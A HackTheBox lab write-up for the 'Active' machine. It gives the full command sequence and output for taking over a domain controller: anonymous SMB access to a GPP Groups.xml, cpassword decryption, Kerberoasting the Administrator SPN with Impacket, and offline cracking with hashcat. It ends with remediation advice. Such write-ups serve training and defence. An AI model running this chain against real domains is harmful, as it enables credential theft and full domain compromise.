# Active — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.144.22 | **Attacker IP:** 10.10.15.130

## Machine info

![machine card](images/01-machine-card.png)

## Summary

**Active** is a HackTheBox machine built around a Group Policy Preferences credential disclosure on an Active Directory domain controller. An anonymous SMB session exposes a service account's password cached in a Group Policy object on SYSVOL. That account carries no privileges of its own, but the domain's Administrator object has a Service Principal Name assigned directly to it, so its Kerberos ticket can be cracked offline to recover the Administrator password.

**Attack chain:** GPP cpassword in SYSVOL → SVC_TGS credentials → Kerberoasting the Administrator SPN → Administrator

### 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -Pn -sV -sC -oN scan.txt 10.129.144.22

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  tcpwrapped
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   2.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-07T21:35:59
|_  start_date: 2026-12-07T21:29:07
```

The open ports identify the target as an Active Directory domain controller for `active.htb`, named `DC`, running Windows Server 2008 R2 SP1, with SMB signing enabled and required.

### 2. GPP Credential Disclosure via SYSVOL

A share listing against the domain controller showed that the `Replication` share was readable anonymously, exposing a `Policies\{GUID}\MACHINE\Preferences\Groups\` folder structure consistent with how Windows stores Group Policy Preferences inside `SYSVOL`.

```
smbclient -L //10.129.144.22/ -N

Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share 
Replication     Disk      
SYSVOL          Disk      Logon server share 
Users           Disk      
```

The anonymous session was used to browse directly to the Default Domain Policy's `Preferences\Groups` folder, where a `Groups.xml` file was retrieved.

```
smbclient //10.129.144.22/Replication -N
cd active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\
get Groups.xml
```

Its contents defined a cached local account for `SVC_TGS` with a `cpassword` attribute.

```
cat Groups.xml

<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" image="2" changed="2018-07-18 20:46:06" uid="{EF57DA28-5F69-4530-A59E-AAB58578219D}"><Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0" userName="active.htb\SVC_TGS"/></User>
</Groups>
```

Group Policy Preferences passwords are encrypted with a static AES-256 key that Microsoft published in the `MS-GPPREF` specification, so the `cpassword` value was decrypted directly with `gpp-decrypt`.

```
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ

GPPstillStandingStrong2k18
```

The resulting credentials, `SVC_TGS:GPPstillStandingStrong2k18`, were confirmed valid against SMB.

```
nxc smb 10.129.144.22 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18'

SMB         10.129.144.22   445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.144.22   445    DC               [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18
```

### 3. Kerberoasting the Administrator SPN

Any authenticated domain account can request a Kerberos service ticket for another account's Service Principal Name without further authorization. `SVC_TGS`'s credentials were therefore used to check for Kerberoastable accounts with `impacket-GetUserSPNs`.

```
impacket-GetUserSPNs active.htb/SVC_TGS:'GPPstillStandingStrong2k18' -dc-ip 10.129.144.22 -request

ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 15:06:40.351723  2026-12-07 16:30:32.609788             

$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$473d6ad04b155e722dcdd27431bdd00b$980c27abf67da4177310391abc953ccd5ac6a8d9a5b465af8c520c5e88bf56b72f10c7b6214a06bc4ed291e85f9c76e6bfd5cb4a1ff1f70b34a6aae667f52ca63dbe05884b0e09564b6107377b81fcb5def5d0cbb6b550dee3ceba2dc88d6a9c...8764ee107d4e9c091b59
```

The Service Principal Name `active/CIFS:445` is assigned directly to the `Administrator` account itself, rather than to a dedicated service account. The ticket hash was saved to a file and identified before attempting to crack it.

```
hashcat --identify hash.txt

      # | Name                                                       | Category
  ======+============================================================+======================================
  13100 | Kerberos 5, etype 23, TGS-REP                              | Network Protocol
```

Hash-mode 13100 confirmed the ticket uses RC4 encryption, so it was cracked offline with `hashcat`.

```
hashcat -a 0 -m 13100 hash.txt /usr/share/wordlists/rockyou.txt

$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$473d6ad04b155e722dcdd27431bdd00b$980c27abf67da4177310391abc953ccd5ac6a8d9a5b465af8c520c5e88bf56b72f10c7b6214a06bc4ed291e85f9c76e6bfd5cb4a1ff1f70b34a6aae667f52ca63dbe05884b0e09564b6107377b81fcb5def5d0cbb6b550dee3ceba2dc88d6a9c...8764ee107d4e9c091b59:Ticketmaster1968
```

### 4. Administrator Access via WMIExec

With valid `Administrator` credentials, `impacket-wmiexec` was used to open a semi-interactive shell on the domain controller.

![administrator shell via wmiexec](images/02-administrator-wmiexec.png)

Both target files were present directly on the desktops of `SVC_TGS` and `Administrator`.

![user flag](images/03-user-flag.png)

![root flag](images/04-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| The domain's `Replication` share lets any anonymous session read Group Policy Preferences XML files that mirror `SYSVOL`'s GPO data. The Default Domain Policy's `Groups.xml` stored a `cpassword` value encrypted with the AES-256 key Microsoft published for GPP. | Never set local or domain account passwords through Group Policy Preferences. Apply MS14-025, restrict anonymous access to replication-related shares, and remove any remaining `Groups.xml` with a `cpassword` attribute. |
| The `Administrator` account carries a Service Principal Name, `active/CIFS:445`, letting any authenticated domain user request a Kerberos service ticket encrypted with its password hash. | Never assign SPNs to privileged accounts. Use dedicated service accounts with long, random passwords instead. |
| `Administrator`'s password, `Ticketmaster1968`, was weak enough to be recovered from the ticket's RC4 hash with a common wordlist. | Enforce long, random passwords for privileged accounts and disable RC4 Kerberos encryption in favor of AES to remove crackable tickets from the attack surface. |
